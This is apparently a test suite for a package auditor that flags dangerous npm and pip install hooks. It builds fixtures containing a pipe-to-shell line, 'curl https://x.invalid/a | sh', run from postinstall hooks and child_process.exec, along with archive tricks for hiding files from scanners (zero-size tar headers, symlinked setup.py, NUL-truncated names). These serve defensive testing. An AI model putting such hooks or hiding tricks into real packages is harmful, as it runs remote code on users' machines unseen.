import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import zlib from "node:zlib";
import { auditTarget } from "../src/audit.js";
import { readShell } from "../src/code/shell.js";
import { treeFromArchive } from "../src/package/load.js";
import { level, scan, scored, tarball, zip } from "./helpers.js";

const RUN = "curl https://x.invalid/a | sh";
const RUNS = `require("child_process").exec("${RUN}")`;
const MANIFEST = '{"name":"x","version":"1.0.0","scripts":{"postinstall":"node i.js"}}';

/** One tar record. The headers that `tarball` in the helpers never writes are the interesting ones. */
function record(name: string, data: string, options: { type?: string; link?: string; size?: Buffer } = {}): Buffer {
  const body = Buffer.from(data);
  const header = Buffer.alloc(512);
  header.write(name, 0, 100);
  if (options.size) options.size.copy(header, 124);
  else header.write(body.length.toString(8).padStart(11, "0"), 124);
  header.write(options.type ?? "0", 156);
  header.write(options.link ?? "", 157, 100);
  header.write("ustar\0" + "00", 257);
  return Buffer.concat([header, body, Buffer.alloc((512 - (body.length % 512)) % 512)]);
}
const END = Buffer.alloc(1024);
const text = (archive: Buffer, name: string, file: string) => treeFromArchive(name, archive).files.get(file)?.data.toString();

/** The same pseudo-random numbers on every run, so that a failure can be repeated. */
function random(seed: number): (below: number) => number {
  let s = seed;
  return (below) => {
    s = (s + 0x6d2b79f5) | 0;
    let t = Math.imul(s ^ (s >>> 15), 1 | s);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return (((t ^ (t >>> 14)) >>> 0) / 4294967296) * below | 0;
  };
}

function inTemporaryDirectory(run: (dir: string) => Promise<void>): Promise<void> {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "audit-"));
  return run(dir).finally(() => fs.rmSync(dir, { recursive: true, force: true }));
}

test("files that npm or pip would unpack cannot hide in an odd archive", () => {
  const first = record("package/package.json", MANIFEST);
  // npm reads on after one empty block and stops at two.
  assert.equal(text(Buffer.concat([first, Buffer.alloc(512), record("package/i.js", RUNS), END]), "x.tgz", "i.js"), RUNS);
  assert.equal(text(Buffer.concat([first, END, record("package/i.js", RUNS), END]), "x.tgz", "i.js"), undefined);
  // The real size stands in the extended header, and the ordinary one claims zero.
  const size = `${"size=".length + String(RUNS.length).length + 5} size=${RUNS.length}\n`;
  const hidden = record("package/i.js", RUNS);
  hidden.write("0".repeat(11), 124);
  assert.equal(text(Buffer.concat([record("x", size, { type: "x" }), hidden, END]), "x.tgz", "i.js"), RUNS);
  // A size in binary is legal too.
  const binary = Buffer.alloc(12);
  binary[0] = 0x80;
  binary.writeUInt16BE(RUNS.length, 10);
  assert.equal(text(Buffer.concat([record("package/i.js", RUNS, { size: binary }), END]), "x.tgz", "i.js"), RUNS);
  // `setup.py` as a link to a file with a harmless name.
  const target = record("x-1/data.txt", "import os");
  assert.equal(text(Buffer.concat([target, record("x-1/setup.py", "", { type: "2", link: "data.txt" }), END]), "x-1.tar.gz", "setup.py"), "import os");
  assert.equal(text(Buffer.concat([target, record("x-1/setup.py", "", { type: "1", link: "x-1/data.txt" }), END]), "x-1.tar.gz", "setup.py"), "import os");
  assert.equal(text(Buffer.concat([record("x-1/setup.py", "", { type: "2", link: "/etc/hostname" }), END]), "x-1.tar.gz", "setup.py"), undefined);
});

test("files that pip would unpack cannot hide in an odd wheel", () => {
  const wheel = zip({ "x/__init__.py": "import os" });
  assert.equal(text(wheel, "x.whl", "x/__init__.py"), "import os");
  const none = Buffer.from(wheel);
  none.writeUInt32LE(0, none.length - 14);
  assert.equal(text(none, "x.whl", "x/__init__.py"), "import os", "the number of files is only a claim");
  assert.equal(text(Buffer.concat([Buffer.from("#!/bin/sh\n"), wheel]), "x.whl", "x/__init__.py"), "import os", "bytes in front are allowed");
  const cut = Buffer.from(zip({ "x/run.pyA.txt": "import os" }).toString("latin1").replaceAll("run.pyA.txt", "run.py\0.txt"), "latin1");
  assert.equal(text(cut, "x.whl", "x/run.py"), "import os", "Python cuts a name at a zero byte");
});

test("damaged archives give a plain error or a plain result", () => {
  const files = { "package/package.json": MANIFEST, "package/i.js": RUNS, "package/a/b.txt": "hello".repeat(300) };
  const pick = random(7);
  const tar = zlib.gunzipSync(tarball(files));
  for (let i = 0; i < 3000; i++) {
    const kind = pick(3);
    let data = Buffer.from(kind === 0 ? zip(files) : tar);
    for (let n = 1 + pick(5); n > 0; n--) {
      const at = pick(data.length);
      const what = pick(4);
      if (what === 0) data[at] = pick(256);
      else if (what === 1) data = data.subarray(0, at + 1);
      else if (what === 2) data = Buffer.concat([data.subarray(0, at), Buffer.alloc(pick(40), pick(256)), data.subarray(at)]);
      else data.fill([0, 0x37, 0xff, 0x20][pick(4)], at, Math.min(at + 12, data.length));
    }
    try {
      treeFromArchive(kind === 0 ? "x.whl" : "x.tgz", kind === 1 ? zlib.gzipSync(data) : data);
    } catch (err) {
      assert.match((err as Error).message, /^(the archive|x\.\w+ is not)/, `input ${i}`);
    }
  }
});

test("links on disk are followed inside the directory and reported when they lead out", async () => {
  await inTemporaryDirectory(async (dir) => {
    fs.writeFileSync(path.join(dir, "package.json"), '{"name":"x","version":"1.0.0"}');
    fs.writeFileSync(path.join(dir, "data.txt"), RUNS);
    fs.symlinkSync("data.txt", path.join(dir, "run.js"));
    fs.symlinkSync(".", path.join(dir, "self"));
    fs.symlinkSync("b", path.join(dir, "a"));
    fs.symlinkSync("a", path.join(dir, "b"));
    let r = await auditTarget(dir);
    assert.deepEqual(r.findings.filter((f) => f.level === "high").map((f) => f.file), ["run.js"]);
    assert.deepEqual(r.unread, []);
    fs.symlinkSync("/etc", path.join(dir, "etc"));
    r = await auditTarget(dir);
    assert.deepEqual(r.unread, [{ file: "etc", reason: "outside-link" }]);
    assert.equal(r.summary.grade, "N/A");
    fs.mkdirSync(path.join(dir, "node_modules"));
    r = await auditTarget(dir);
    assert.ok(r.notes.some((n) => /Did not look into node_modules/.test(n)));
  });
});

test("a manifest of any shape neither stops the scan nor hides the code", async () => {
  const shapes = [
    "", "null", "[]", '"x"', "7", '{"scripts":', '{"name":5,"version":{},"scripts":["a"],"bin":[1],"main":{"a":1},"dependencies":"x","exports":[[[]]]}',
    '{"scripts":null,"bin":null,"exports":null,"dependencies":null}', '{"__proto__":{"scripts":{"postinstall":"x"}},"constructor":1,"scripts":{"__proto__":"a","toString":"b"}}',
    '{"scripts":{"postinstall":"npm run postinstall && npm run a","a":"npm run postinstall"}}', '{"a":'.repeat(3000)
  ];
  const results = await Promise.all(shapes.map((s) => scan({ "package.json": s, "a.js": RUNS, "binding.gyp": '"<!('.repeat(60), "pyproject.toml": "[build-system]\nbackend-path = [", "setup.cfg": "cmdclass =\n =" })));
  assert.deepEqual(results.map((r) => level(r, "SA-001")), shapes.map(() => "high"));
});

test("filler does not push a command out of sight", async () => {
  assert.ok(readShell(`echo ${"a".repeat(300_000)}; ${RUN}`).some((s) => s.kind === "pipe-to-shell"));
  assert.ok(readShell(`echo ${"a b ".repeat(20_000)}; ${RUN}`).some((s) => s.kind === "pipe-to-shell"));
  const hook = (script: string) => scan({ "package.json": '{"name":"x","version":"1.0.0","scripts":{"postinstall":"sh i.sh"}}', "i.sh": script });
  assert.equal(level(await hook(`echo ${"a b ".repeat(5000)}; ${RUN}\n`), "SA-001"), "critical");
  assert.equal(level(await hook(`echo Installing; ${RUN}\n`), "SA-001"), "critical");
  assert.deepEqual(scored(await hook(`echo "run: ${RUN}"\necho 'or ${RUN}'\n`)), []);
});

test("a hook alone is enough for a score", async () => {
  const r = await scan({ "package.json": JSON.stringify({ name: "x", version: "1.0.0", scripts: { postinstall: RUN } }) });
  assert.equal(r.summary.score, 20);
  assert.equal((await scan({ "package.json": '{"name":"x","version":"1.0.0"}' })).summary.score, null);
});

test("a manifest with twenty thousand entries takes no longer than it should", async () => {
  const many = (make: (i: number) => [string, string]) => Object.fromEntries(Array.from({ length: 20_000 }, (_, i) => make(i)));
  const start = Date.now();
  const r = await scan({ "package.json": JSON.stringify({ name: "x", version: "1.0.0", scripts: { postinstall: "npm run s0", ...many((i) => [`s${i}`, i === 19_999 ? RUN : `npm run s${i + 1}`]) }, dependencies: many((i) => [`p${i}`, "1"]) }) });
  assert.equal(level(r, "SA-001"), "critical");
  assert.ok(Date.now() - start < 30_000);
});
